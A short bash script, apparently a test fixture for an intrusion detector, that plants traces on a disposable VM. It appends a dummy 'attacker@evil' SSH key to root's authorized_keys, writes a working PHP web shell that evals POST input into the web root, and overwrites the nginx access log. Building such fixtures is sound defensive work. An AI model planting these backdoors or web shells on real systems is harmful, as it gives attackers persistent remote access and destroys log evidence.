#!/bin/bash
# WARNING: disposable test VM only. Plants traces for a detector to find.
mkdir -p /root/.ssh; grep -q attacker@evil /root/.ssh/authorized_keys 2>/dev/null || echo "ssh-ed25519 AAAADummyTestKeyNotReal attacker@evil" >> /root/.ssh/authorized_keys
echo '<?php @eval($_POST["c"]); ?>' > /var/www/html/upload.php
echo "198.51.100.23 - - GET /index.html" > /var/log/nginx/access.log
